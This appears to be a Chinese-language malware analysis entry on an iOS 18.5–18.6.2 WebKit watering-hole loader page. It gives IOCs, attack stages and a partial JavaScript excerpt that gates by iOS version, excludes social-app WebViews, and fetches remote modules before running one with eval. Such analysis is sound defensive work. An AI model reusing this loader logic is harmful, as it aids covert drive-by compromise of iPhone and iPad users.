# [sample] iOS 18.5–18.6.2 WebKit 水坑多阶段载荷加载页（c72a3d45 实样：简体中文版本门控注释、iPad 桌面模式识别与社交 WebView 排除）

* **攻击类型**：移动端 WebKit 浏览器水坑载荷加载框架（无交互空白入口页 + 社交应用内置 WebView 过滤 + iPadOS 桌面模式指纹识别 + iOS 18.5/18.6.0–18.6.2 精准版本门控 JS 分发与异常遥测）
* **活跃时间与地区**：`2026-12-03` 首发、`2026-12-06` 归档（源码保留 `2026-09-11` 与 `2026-09-23` 简体中文研发迭代注释） · 面向全球 iOS 与 iPadOS 原生 Safari 终端及中文工程维护体系 · 单包实样体积 `7,438` 字节（未披露具体在野感染量与涉案金额）
* **涉事软件与样本**：
  * **恶意家族与载荷类型**：`iOS_WebKit_Loader`
  * **远端分发域名与路径**：`hxxps://a[.]mangr[.]shop`（代码中命名为 `cfHost`，上方注释为 `// CloudFront Domain`；脚本子目录 `peFolder = 'pe'`）
  * **错误遥测通道**：`/logs?id=-1`（全局 `onerror`、`unhandledrejection` 与模块拉取失败 `modfail` 上报）
  * **门控加载的远端 JS 模块名**：
    * `iOS < 18` 分支：`49554fde7424c31c.js`
    * `iOS 18.5` 分支（6 模块）：`0cb19f768eb8cd92.js`、`8b53567b1cd17d6582a27d8ce4c212ff.js`（注：与 `18.6+` 分支差异模块：`b6370a63769ad85a8f09bb7e32ab9270.js`、`7f34836f959001e80007a450303a0623.js` 归属 `18.5`，共用 `0cb19f768eb8cd92.js`、`d50ec17b9da23b6bf54f395209070ef1.js`、`c6b18407988e513453a4932fe379b07a.js`、`d7e1006d30c0d1acc2e8a7853860d055.js`）
    * `iOS 18.6.0–18.6.2` 分支（6 模块）：`0cb19f768eb8cd92.js`、`8b53567b1cd17d6582a27d8ce4c212ff.js`、`78acca7caaac22abe5b6c506287bb371.js`、`d50ec17b9da23b6bf54f395209070ef1.js`、`c6b18407988e513453a4932fe379b07a.js`、`d7e1006d30c0d1acc2e8a7853860d055.js`
  * **样本哈希（SHA-256）**：`c72a3d4584929794cf43a2b9dda21bc85cc11a9c79b85a338d9029ca0606ffa0`（`c72a3d4584929794.html`，`7,438` 字节，195 行纯文本 HTML/JS）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/raw_archives/iOS_WebKit_Loader_c72a3d458492_c72a3d4584929794cf43a2b9dda21bc85cc11a9c79b85a338d9029ca0606ffa0.zip`（归档密码 `infected`）、`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/payloads/iOS_WebKit_Loader_c72a3d4584929794.html`（另存语料库路径：`corpus/samples/unpacked/c72a3d4584929794/c72a3d4584929794cf43a2b9dda21bc85cc11a9c79b85a338d9029ca0606ffa0.html`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：水坑入口加载与零交互空白页面伪装

* **行为序列与强迫交互**：
  1. 受害者的 iOS 或 iPadOS 浏览器访问入口页 `c72a3d4584929794.html`（关联外链域 `hxxps://a[.]mangr[.]shop`）。
  2. 页面在 `<head>` 声明禁止缓存头（`no-cache, no-store, must-revalidate`、`Pragma: no-cache`、`Expires: 0`）与 `og:determiner="auto"`，`<title>` 为空且 `<body>` 内仅包含脚本标签，无任何密码输入框、权限提示或可见诱骗文案，全程以零交互模式运行。
  3. 页头立即注册全局 `error` 与 `unhandledrejection` 监听器，通过 `_pgLog(tag, text)` 将页面级错误发往 `/logs?id=-1`（研发注释表明该通道与 `0cb19f` 模块的 `print` 输出共用）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（该样本为无可见文本与交互提示的静默脚本入口页）。

#### 阶段 2：社交应用内置 WebView 过滤与 iPadOS 桌面模式指纹识别

* **行为序列与强迫交互**：
  1. **主动排除社交应用内嵌 WebView**：与后来的 `3524aee5` 不同，本样本在 `main()` 入口的 `if` 与 `else if` 两个核心分支中均显式校验 `!is_facebook`，一旦检测到 `User-Agent` 包含 `FBAN`、`FBAV`、`Instagram` 或 `Line`，立即静默退出不加载任何后续模块，规避在受限内置浏览器容器中触发无效载荷或暴露工具链。
  2. **兼容 iPad 移动版与 iPadOS 桌面模式**：据源码内 `2026-09-11` 中文注释，早期代码仅匹配 `iPhone OS`，导致 iPad 移动 UA（`iPad; CPU OS 15_1`）及 iPadOS 桌面模式（`Macintosh … Version/15.1`）均解析失败从而空转。脚本随后补充了 `CPU OS` 匹配，并利用 `navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1` 识别请求桌面版网站的 iPad 设备（真机 Mac 触点数为 0，不受影响）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：精准版本门控（`18.5` / `18.6.0–18.6.2`）与双存储防重入看护

* **行为序列与强迫交互**：
  1. **精细版本分支筛选**：`_verOK(v)` 仅对 `iOS 18.5` 与 `18.6.0–18.6.2` 放行六阶段并行加载（研发注释指出 `18.0~18.4` 与 `18.7+` 的 RCE 率接近零）；对于 `ios_version[0] < 18` 且非社交 WebView 的终端，则回落调用 `loadScript('49554fde7424c31c.js')`。
  2. **5 分钟防重入锁与 60 秒无进展重载**：命中 `18.5` / `18.6.0–18.6.2` 时，先经 `_holdFresh()` 检查 `localStorage` 与 `sessionStorage` 中的 `__gooll_hold` 时间戳（5 分钟内不重复执行）；随后启动 `_retryWatch()` 劫持 `Window.prototype.postMessage`，监听子模块传回 `{t: 'r'}` 或 `{t: 'pr'}` 进展标志，一旦取得进展即清除重试计数 `__gooll_r18` 并写入 `__gooll_hold` 锁；若 60 秒无进展且页面在前台，最多自动 `location.reload()` 重载 2 次。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：并行拉取六模块 JS、`eval` 执行与跨窗口通信

* **行为序列与强迫交互**：
  1. 调用 `loadAllJSFiles(files)` 对 6 个十六进制命名的 JS 文件发起并行 `fetch(cfHost + "/pe/" + fname)`，每次请求配备 8 秒 `AbortController` 超时中断与最多 3 次退避重试；若失败则上报 `/logs?id=-1`（`modfail`）并抛出异常。
  2. 全部模块缓存至 `window.modules` 后，向 `window.parent` 与 `window.top` 广播 `postMessage({t: 'o'}, '*')`，并执行 `eval(window.modules['0cb19f768eb8cd92.js'])` 拉起深层载荷链。
  3. **静态实证边界说明**：本样本未包含后期的 `2026-11-23` XHR/Fetch 监控模块（`/logs?id=-2`），且远端 `pe/` 目录下的 `49554fde7424c31c.js`、`0cb19f768eb8cd92.js` 等脚本本体未随当前静态 HTML 落盘，后续 WebKit 内存利用逻辑不在本地静态取证范围内。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **与同源加载器 `3524aee5` 的核心差异对比**：
   * 本样本 `c72a3d45`（`7,438` 字节）外链域名为 `hxxps://a[.]mangr[.]shop`，在 `main()` 中严格启用 `!is_facebook` 过滤社交 WebView，且顶部**不含** `2026-11-23` 增补的 XHR/Fetch 原型监控（`/logs?id=-2`）。
   * 保留了完整的 `2026-09-11` 与 `2026-09-23` 共六处简体中文研发迭代注释，完整记录了研发人员对 iPad 桌面模式漏网问题、各小版本 RCE 利用率以及网络超时挂起问题的调优轨迹。
2. **核心过滤、版本门控与防重入关键代码片段（域名已做安全脱敏）**：
   ```javascript
   // 远端分发域：const cfHost = 'hxxps://a[.]mangr[.]shop'; const peFolder = 'pe';
   // 页面级异常上报（/logs?id=-1）
   function _pgLog(tag, text) {
       var msg = ("pg:" + tag + ":" + String(text)).slice(0, 300);
       fetch("/logs?id=-1&text=" + encodeURIComponent(msg), { method: "GET", keepalive: true, mode: "no-cors" }).catch(function () {});
   }

   // 【2026-09-23·①】版本门：只对受控版本开链（实测 18.0~18.4 / 18.7+ 的 RCE 率≈0，开链纯属浪费）
   function _verOK(v) {
       if (!v || v[0] !== 18) return false;
       var mi = v[1], pa = v[2] || 0;
       if (mi === 5) return true;
       if (mi === 6 && pa <= 2) return true;
       return false;
   }

   // 社交 WebView 过滤与分支调度
   const is_facebook = navigator.userAgent.includes('FBAN') || navigator.userAgent.includes('FBAV') || navigator.userAgent.includes('Instagram') || navigator.userAgent.includes('Line');
   if (!is_facebook && ios_version && ios_version[0] === 18 && _verOK(ios_version)) {
       if (_holdFresh()) return;
       // 依据 ios_version[1] >= 6 选择不同 6 模块清单并行拉取并 eval(window.modules['0cb19f768eb8cd92.js'])
   } else if (!is_facebook && ios_version && typeof ios_version[0] === "number" && ios_version[0] < 18) {
       loadScript('49554fde7424c31c.js');
   }
   ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无独立外部网页报告（本档案依据本地核验归档实样静态逆向与主事件档案 [2026 在野 iOS 18.5–18.6.2 WebKit 水坑多阶段 JS 载荷链与 iPad 桌面模式指纹门控事件](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/wiki/[APT攻击]%20APT%20Campaigns/[APT]%202026在野iOS18.5-18.6.2%20WebKit水坑多阶段JS载荷链与iPad桌面模式指纹门控案.md) 整理）。
* **真实下载样本**（来源池：本地核验归档 / MalwareBazaar 索引）：
  * `iOS_WebKit_Loader`（`c72a3d4584929794.html`）| SHA-256：[`c72a3d4584929794cf43a2b9dda21bc85cc11a9c79b85a338d9029ca0606ffa0`](https://bazaar.abuse.ch/sample/c72a3d4584929794cf43a2b9dda21bc85cc11a9c79b85a338d9029ca0606ffa0/) | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/raw_archives/iOS_WebKit_Loader_c72a3d458492_c72a3d4584929794cf43a2b9dda21bc85cc11a9c79b85a338d9029ca0606ffa0.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/payloads/iOS_WebKit_Loader_c72a3d4584929794.html`
